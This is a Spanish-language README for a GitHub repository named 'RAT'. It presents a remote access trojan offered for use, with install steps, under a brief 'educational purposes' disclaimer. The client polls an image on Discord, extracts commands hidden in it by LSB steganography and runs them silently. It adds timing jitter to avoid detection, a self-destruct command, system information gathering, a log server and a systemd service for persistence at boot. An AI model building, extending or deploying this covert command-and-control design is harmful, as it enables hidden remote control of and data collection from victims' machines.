# RAT - Scripts de Esteganografía y Comunicación

Este repositorio contiene una colección de scripts en Python para implementar un sistema de comunicación encubierta usando esteganografía LSB en imágenes, integrado con Discord para transmisión y ejecución remota de comandos.

## Descripción General

El sistema permite:
- Ocultar metadatos o comandos en imágenes PNG usando Least Significant Bit (LSB).
- Enviar imágenes a un canal de Discord vía webhook.
- Descargar imágenes desde Discord y extraer comandos ocultos en segundo plano.
- Ejecutar comandos del sistema de forma silenciosa.

## Scripts Incluidos

### 1. `steganography.py`
**Funcionalidad**: Esteganografía LSB para ocultar y extraer texto en imágenes PNG.

- `hide_text(image_path, text, output_path)`: Oculta un string en una imagen y guarda el resultado.
- `extract_text(image_path)`: Extrae el texto oculto de una imagen.

**Uso**:
```python
from steganography import hide_text, extract_text
hide_text('original.png', 'comando secreto', 'oculta.png')
texto = extract_text('oculta.png')
```

### 2. `discord_webhook.py`
**Funcionalidad**: Envía imágenes a un canal de Discord usando un webhook.

- `send_image_to_discord(webhook_url, image_path, message)`: Sube una imagen con un mensaje opcional.

**Uso**:
```python
from discord_webhook import send_image_to_discord
send_image_to_discord('https://discord.com/api/webhooks/...', 'imagen.png', 'Mensaje')
```

### 3. `client_steganography.py`
**Funcionalidad**: Cliente que descarga imágenes de una URL (ej. Discord) en memoria, extrae texto oculto y ejecuta comandos con jitter para simular tráfico humano. Incluye auto-destrucción.

- `download_and_extract(url, base_delay)`: Bucle infinito que consulta la URL, extrae texto y lo procesa.
- Auto-destrucción al recibir 'SELF_DESTRUCT'.

**Uso**:
```python
from client_steganography import download_and_extract
download_and_extract('https://ejemplo.com/imagen.png', 10)  # Delay base de 10s
```

### 4. `command_executor.py`
**Funcionalidad**: Ejecuta comandos del sistema de forma silenciosa, capturando salida y errores.

- `execute_command(command)`: Ejecuta un comando y devuelve el resultado como string.

**Uso**:
```python
from command_executor import execute_command
resultado = execute_command('ls -la')
print(resultado)
```

### 5. `launcher.py`
**Funcionalidad**: Automatiza el proceso de ocultar un comando en una imagen y enviarlo a Discord.

- Pide un comando por consola, lo oculta y sube la imagen.

**Uso**:
```bash
python launcher.py
```

### 6. `system_info.py`
**Funcionalidad**: Recopila información básica del sistema.

- `get_system_info()`: Devuelve hostname, OS, IP privada, RAM total y CPU uso como JSON.

**Uso**:
```python
from system_info import get_system_info
info = get_system_info()
```

### 7. `server.py`
**Funcionalidad**: Servidor Flask para recibir logs y mostrar dashboard.

- `/upload` (POST): Recibe JSON y guarda en logs.txt.
- `/dashboard` (GET): Muestra logs en tabla HTML con dark mode.

**Uso**:
```bash
python server.py
```

### 8. `script.service`
**Funcionalidad**: Archivo systemd para ejecutar el cliente al arrancar.

- Copia a `/etc/systemd/system/` y habilita con systemctl.

## Instalación

1. Clona el repositorio:
   ```bash
   git clone https://github.com/guilhermeitalorodriguesmarques-jpg/RAT.git
   cd RAT
   ```

2. Instala dependencias:
   ```bash
   pip install Pillow requests flask setproctitle psutil
   ```

## Cómo Funciona el Sistema Completo

1. **Servidor/Emisor**:
   - Usa `steganography.py` para ocultar un comando en una imagen.
   - Usa `discord_webhook.py` para enviar la imagen a Discord.

2. **Cliente/Receptor**:
   - `client_steganography.py` monitorea una URL de imagen en Discord.
   - Descarga la imagen en memoria, extrae el comando oculto.
   - Usa `command_executor.py` para ejecutar el comando silenciosamente.
   - Repite con jitter para evitar patrones detectables.

## Notas de Seguridad

- Este sistema es para fines educativos. No lo uses para actividades maliciosas.
- Las imágenes deben ser PNG para compatibilidad.
- El jitter simula tráfico humano, pero no es infalible contra detección avanzada.
- Asegúrate de que las URLs y webhooks sean seguros.

## Requisitos

- Python 3.6+
- Pillow
- requests
- flask
- setproctitle
- psutil

## Licencia

Este proyecto es de código abierto. Úsalo responsablemente.